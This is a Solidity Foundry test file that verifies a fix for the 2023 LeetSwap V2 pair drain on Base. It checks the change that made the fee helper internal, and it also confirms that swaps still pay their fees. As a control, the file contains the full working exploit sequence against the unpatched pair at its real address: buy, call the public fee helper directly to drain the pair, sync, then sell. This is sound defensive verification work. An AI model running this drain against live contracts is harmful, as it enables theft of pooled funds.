// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the LeetSwap V2 (Base, July 2023) pair drain.
//
// The fix (patch/fix.diff): LeetSwapV2Pair._transferFeesSupportingTaxTokens() is
// `internal` instead of `public`. swap() still uses it (via _update0/_update1) to move
// trading fees to the `fees` contract; outside callers can no longer reach it. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-08-Leetswap_exp -vv

interface ILeetSwapPairPatchTest {
    function _transferFeesSupportingTaxTokens(address token, uint256 amount) external returns (uint256);
    function sync() external;
    function getReserves() external view returns (uint256, uint256, uint256);
    function fees() external view returns (address);
}

contract LeetswapPatchTest is Test {
    IERC20 constant WETH = IERC20(0x4200000000000000000000000000000000000006);
    IERC20 constant axlUSDC = IERC20(0xEB466342C4d449BC9f53A865D5Cb90586f405215);
    Uni_Router_V2 constant Router = Uni_Router_V2(0xfCD3842f85ed87ba2889b4D35893403796e67FF1);
    ILeetSwapPairPatchTest constant Pair = ILeetSwapPairPatchTest(0x94dAC4a3Ce998143aa119c05460731dA80ad90cf);

    uint256 constant SEED = 0.001 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x94dac4a3ce998143aa119c05460731da80ad90cf.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 2_031_746);
        vm.label(address(WETH), "WETH");
        vm.label(address(axlUSDC), "axlUSDC");
        vm.label(address(Router), "Router");
        vm.label(address(Pair), "Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(Pair), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _swap(IERC20 tokenIn, IERC20 tokenOut, uint256 amountIn, address to) internal {
        tokenIn.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(tokenIn);
        path[1] = address(tokenOut);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, to, block.timestamp);
    }

    // Step 1 of test/Leetswap_exp.sol: seed 0.001 WETH and buy a little axlUSDC.
    function _seedAndBuy() internal {
        deal(address(WETH), address(this), SEED);
        _swap(WETH, axlUSDC, SEED, address(this));
    }

    // Step 2: the direct call into the fee helper, draining all but 100 wei of axlUSDC.
    function _drain() internal {
        Pair._transferFeesSupportingTaxTokens(address(axlUSDC), axlUSDC.balanceOf(address(Pair)) - 100);
    }

    // Steps 3-4: sync() and sell the axlUSDC back for WETH.
    function _syncAndSell() internal {
        Pair.sync();
        _swap(axlUSDC, WETH, axlUSDC.balanceOf(address(this)), address(this));
    }

    /// Control: the unpatched pair is drained of its WETH (same attack, same fork block).
    function test_vulnerable_exploitDrainsWeth() public {
        uint256 pairWethBefore = WETH.balanceOf(address(Pair));
        _seedAndBuy();
        _drain();
        _syncAndSell();
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH.balanceOf(address(Pair)), 18);
        assertGt(WETH.balanceOf(address(this)), 120 ether, "vulnerable pair should be drained");
    }

    /// The patched pair: the direct helper call reverts, the rest of the attack runs at a fair price.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(Pair));
        _seedAndBuy();
        uint256 pairUsdcAfterBuy = axlUSDC.balanceOf(address(Pair));
        (, uint256 reserve1AfterBuy,) = Pair.getReserves();

        // No external function has this selector any more: empty revert data.
        uint256 drainAmount = pairUsdcAfterBuy - 100;
        vm.expectRevert(bytes(""));
        Pair._transferFeesSupportingTaxTokens(address(axlUSDC), drainAmount);
        assertEq(axlUSDC.balanceOf(address(Pair)), pairUsdcAfterBuy, "pair keeps its axlUSDC");

        // The rest of the attack still runs, but sync() has nothing to commit.
        _syncAndSell();
        (, uint256 reserve1AfterSync,) = Pair.getReserves();
        emit log_named_decimal_uint("patched: pair axlUSDC reserve after buy", reserve1AfterBuy, 6);
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("patched: pair WETH after", WETH.balanceOf(address(Pair)), 18);
        assertGt(reserve1AfterSync, 200_000e6, "axlUSDC reserve was never collapsed");
        assertLt(WETH.balanceOf(address(this)), SEED, "attacker must not profit");
        assertGe(WETH.balanceOf(address(Pair)), pairWethBefore, "pair WETH is not drained");
    }

    /// The patch keeps swaps working, and swap fees still reach the fees contract through the
    /// now-internal helper.
    function test_patched_swapsStillPayFeesToFeesContract() public {
        _applyPatch();
        address feesContract = Pair.fees();
        address user = makeAddr("user");
        deal(address(WETH), user, 1 ether);

        uint256 feesWethBefore = WETH.balanceOf(feesContract);
        vm.startPrank(user);
        _swap(WETH, axlUSDC, 1 ether, user);
        uint256 usdcOut = axlUSDC.balanceOf(user);
        emit log_named_decimal_uint("patched: user axlUSDC for 1 WETH", usdcOut, 6);
        assertGt(usdcOut, 1_000e6, "user gets a market-priced amount of axlUSDC");
        assertGt(WETH.balanceOf(feesContract), feesWethBefore, "WETH trading fee moved to fees contract");

        uint256 feesUsdcBefore = axlUSDC.balanceOf(feesContract);
        _swap(axlUSDC, WETH, usdcOut, user);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: user WETH after round trip", WETH.balanceOf(user), 18);
        assertGt(axlUSDC.balanceOf(feesContract), feesUsdcBefore, "axlUSDC trading fee moved to fees contract");
        assertGt(WETH.balanceOf(user), 0.99 ether, "round trip only loses the trading fees");
        assertEq(axlUSDC.balanceOf(user), 0);
    }
}
